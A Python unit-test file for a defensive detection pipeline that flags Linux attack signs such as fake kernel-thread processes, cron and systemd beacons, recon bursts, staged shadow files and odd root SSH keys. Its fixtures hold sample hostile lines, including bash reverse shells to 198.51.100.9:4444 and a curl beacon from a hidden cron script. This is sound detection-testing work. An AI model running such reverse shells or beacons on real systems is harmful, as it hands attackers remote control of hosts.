"""Deterministic Linux attack detections added after the raw-collection test (2026-12-21):
masquerading process, cron-body C2 beacon, host-enumeration burst, and an unusual root SSH key.
Each has a benign counter-case so it does not fire on normal admin/service activity.
"""
import os
import sys
import unittest

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
for _p in (os.path.join(ROOT, "tests"), os.path.join(ROOT, "modules/backend")):
    if _p not in sys.path:
        sys.path.insert(0, _p)

import _optional_deps  # noqa: F401,E402
from services.fusion import correlate  # noqa: E402
from services.fusion.mappers.agentic import map_agentic  # noqa: E402

HOST = {"C.aaa": "lnx-01"}


def fuse(collected):
    ents, rels = map_agentic(collected, run_id="r1", hostnames=HOST)
    g = correlate.assemble("c", [(ents, rels)], ["r1"], min_severity="informational")
    return g


def titles(g):
    return " || ".join(f.title for f in g.findings)


class Masquerade(unittest.TestCase):
    def test_a_bracketed_name_on_a_real_binary_is_flagged(self):
        g = fuse({"Linux.Sys.Pslist": [{"Pid": 2790, "Name": "sh", "Exe": "/usr/bin/dash",
                                        "CommandLine": "[kworker/0:2] -c while sleep 900; do /tmp/.x/k; done",
                                        "ClientId": "C.aaa", "Hostname": "lnx-01"}]})
        self.assertIn("masquerading as a kernel thread", titles(g).lower())

    def test_a_real_kernel_thread_and_a_normal_process_are_not(self):
        g = fuse({"Linux.Sys.Pslist": [
            {"Pid": 7, "Name": "kworker/0:0", "Exe": "", "CommandLine": "", "ClientId": "C.aaa", "Hostname": "lnx-01"},
            {"Pid": 900, "Name": "nginx", "Exe": "/usr/sbin/nginx", "CommandLine": "nginx: worker process",
             "ClientId": "C.aaa", "Hostname": "lnx-01"}]})
        self.assertNotIn("masquerading", titles(g).lower())


class CronBeacon(unittest.TestCase):
    def test_a_temp_dir_cron_script_hitting_an_external_ip_is_a_beacon(self):
        g = fuse({"Linux.Sys.Crontab/CronScripts": [
            {"OSPath": "/var/tmp/.sys/update.sh", "Content": "#!/bin/sh\ncurl -s http://203.0.113.50/beacon",
             "ClientId": "C.aaa", "Hostname": "lnx-01"}]})
        self.assertIn("beaconing to an external address", titles(g).lower())
        self.assertTrue(any(e.type == "ioc" and e.label == "203.0.113.50" for e in g.entities.values()))

    def test_the_backup_cron_and_apt_mirror_do_not_fire(self):
        g = fuse({"Linux.Sys.Crontab": [
            {"Command": "tar -czf /var/backups/etc.tgz /etc", "Path": "/etc/cron.d/etc-backup", "Hostname": "lnx-01", "ClientId": "C.aaa"}],
            "Linux.Sys.Crontab/CronScripts": [
            {"OSPath": "/etc/cron.daily/apt-compat", "Content": "#!/bin/sh\napt-get -q update  # 192.168.1.1 internal",
             "Hostname": "lnx-01", "ClientId": "C.aaa"}]})
        self.assertNotIn("beaconing", titles(g).lower())        # private IP + standard cron dir


class ReconBurst(unittest.TestCase):
    def test_an_enumeration_cluster_in_one_history_is_flagged(self):
        # a real attacker: 3 strong situational-awareness commands (id, sudo -n, whoami) + weak ones
        g = fuse({"Linux.Sys.BashHistory": [{"OSPath": "/home/deploy/.bash_history", "Line": c, "Hostname": "lnx-01", "ClientId": "C.aaa"}
                                            for c in ("whoami", "id", "sudo -n true", "cat /etc/passwd", "uname -a", "ps aux")]})
        self.assertIn("enumeration in deploy shell history", titles(g).lower())

    def test_normal_admin_history_is_not(self):
        g = fuse({"Linux.Sys.BashHistory": [{"OSPath": "/home/opsadmin/.bash_history", "Line": c, "Hostname": "lnx-01", "ClientId": "C.aaa"}
                                            for c in ("sudo apt-get update", "sudo systemctl restart app", "tail -n 200 /var/log/syslog", "df -h")]})
        self.assertNotIn("enumeration", titles(g).lower())

    def test_a_busy_sre_troubleshooting_is_not(self):
        # daily admin tools (no strong signals) must not fire, however many -- benign-host test 2026-12-21
        g = fuse({"Linux.Sys.BashHistory": [{"OSPath": "/home/sre/.bash_history", "Line": c, "Hostname": "lnx-01", "ClientId": "C.aaa"}
                                            for c in ("uname -a", "netstat -tlnp", "ss -s", "cat /etc/passwd", "ps aux", "hostname")]})
        self.assertNotIn("enumeration", titles(g).lower())


class StagedCredFile(unittest.TestCase):
    def test_a_shadow_copy_outside_etc_is_flagged(self):
        g = fuse({"Linux.Sys.Crontab/CronScripts": [
            {"OSPath": "/var/tmp/.sys/s.txt", "Content": "root:*:20767:0:99999:7:::\ndaemon:*:20767:0:99999:7:::\nbin:*:20767:0:99999:7:::",
             "Hostname": "lnx-01", "ClientId": "C.aaa"}]})
        self.assertIn("credential file (shadow/passwd) copied to a staging path", titles(g).lower())

    def test_the_real_etc_shadow_and_a_normal_script_do_not_fire(self):
        g = fuse({"Linux.Sys.Crontab/CronScripts": [
            {"OSPath": "/etc/shadow", "Content": "root:*:20767:0:99999:7:::\ndaemon:*:20767:0:99999:7:::\nbin:*:20767:0:99999:7:::",
             "Hostname": "lnx-01", "ClientId": "C.aaa"},
            {"OSPath": "/etc/cron.daily/backup", "Content": "#!/bin/sh\ntar -czf /var/backups/etc.tgz /etc",
             "Hostname": "lnx-01", "ClientId": "C.aaa"}]})
        self.assertNotIn("credential file", titles(g).lower())


class BenignScript(unittest.TestCase):
    def test_a_cron_script_curling_an_internal_endpoint_is_not_flagged(self):
        g = fuse({"Linux.Sys.Crontab/CronScripts": [
            {"OSPath": "/opt/mon/report.sh", "Content": "#!/bin/sh\ncurl -s --max-time 5 http://10.0.0.20:9090/metrics > /dev/null",
             "Hostname": "lnx-01", "ClientId": "C.aaa"}]})
        t = titles(g).lower()
        self.assertNotIn("beaconing", t)
        self.assertNotIn("suspicious cron", t)

    def test_a_reverse_shell_in_a_script_body_still_fires(self):
        g = fuse({"Linux.Sys.Crontab/CronScripts": [
            {"OSPath": "/opt/x/run.sh", "Content": "#!/bin/sh\nbash -i >& /dev/tcp/198.51.100.9/4444 0>&1",
             "Hostname": "lnx-01", "ClientId": "C.aaa"}]})
        # /dev/tcp/<external-ip> is a reverse shell to an external host, so it surfaces as a beacon.
        self.assertIn("external address", titles(g).lower())


class SystemdService(unittest.TestCase):
    def test_a_service_beaconing_to_an_external_address_is_flagged(self):
        g = fuse({"Linux.Sys.Services": [
            {"Name": "sysmon-agent.service", "ExecStart": "/usr/bin/curl -s --max-time 3 http://203.0.113.50:8080/beacon",
             "Hostname": "lnx-01", "ClientId": "C.aaa"}]})
        self.assertIn("beaconing to an external address", titles(g).lower())

    def test_a_health_service_curling_an_internal_endpoint_is_not(self):
        g = fuse({"Linux.Sys.Services": [
            {"Name": "nginx-health.service", "ExecStart": "/usr/bin/curl -sf http://127.0.0.1:8080/healthz",
             "Hostname": "lnx-01", "ClientId": "C.aaa"}]})
        t = titles(g).lower()
        self.assertNotIn("beaconing", t)
        self.assertNotIn("suspicious systemd", t)

    def test_a_reverse_shell_service_is_flagged(self):
        g = fuse({"Linux.Sys.Services": [
            {"Name": "x.service", "ExecStart": "/bin/bash -i >& /dev/tcp/198.51.100.9/4444 0>&1",
             "Hostname": "lnx-01", "ClientId": "C.aaa"}]})
        self.assertIn("systemd service", titles(g).lower())


class FileCapability(unittest.TestCase):
    def test_cap_setuid_is_flagged_as_privesc(self):
        g = fuse({"Linux.Sys.Getcap": [{"OSPath": "/usr/local/bin/.syscache", "Capabilities": "cap_setuid=ep",
                                        "Hostname": "lnx-01", "ClientId": "C.aaa"}]})
        self.assertIn("file capability (privesc vector)", titles(g).lower())

    def test_cap_net_raw_on_ping_is_not(self):
        g = fuse({"Linux.Sys.Getcap": [{"OSPath": "/usr/bin/ping", "Capabilities": "cap_net_raw=ep",
                                        "Hostname": "lnx-01", "ClientId": "C.aaa"}]})
        self.assertNotIn("privesc vector", titles(g).lower())

    def test_cap_net_bind_service_is_not(self):
        g = fuse({"Linux.Sys.Getcap": [{"OSPath": "/usr/bin/python3.12", "Capabilities": "cap_net_bind_service=ep",
                                        "Hostname": "lnx-01", "ClientId": "C.aaa"}]})
        self.assertNotIn("privesc vector", titles(g).lower())


class RootKey(unittest.TestCase):
    def test_a_root_key_with_a_non_standard_comment_is_a_lead(self):
        g = fuse({"Linux.Ssh.AuthorizedKeys": [{"OSPath": "/root/.ssh/authorized_keys", "comment": "mail",
                                                "keytype": "ssh-ed25519", "Hostname": "lnx-01", "ClientId": "C.aaa"}]})
        self.assertIn("unusual ssh key granting root login", titles(g).lower())

    def test_a_user_key_and_a_root_key_with_a_proper_comment_are_not(self):
        g = fuse({"Linux.Ssh.AuthorizedKeys": [
            {"OSPath": "/home/deploy/.ssh/authorized_keys", "comment": "deploy@corp.example", "keytype": "ssh-ed25519",
             "Hostname": "lnx-01", "ClientId": "C.aaa"},
            {"OSPath": "/root/.ssh/authorized_keys", "comment": "root@admin-host", "keytype": "ssh-ed25519",
             "Hostname": "lnx-01", "ClientId": "C.aaa"}]})
        self.assertNotIn("unusual ssh key", titles(g).lower())


if __name__ == "__main__":
    unittest.main()
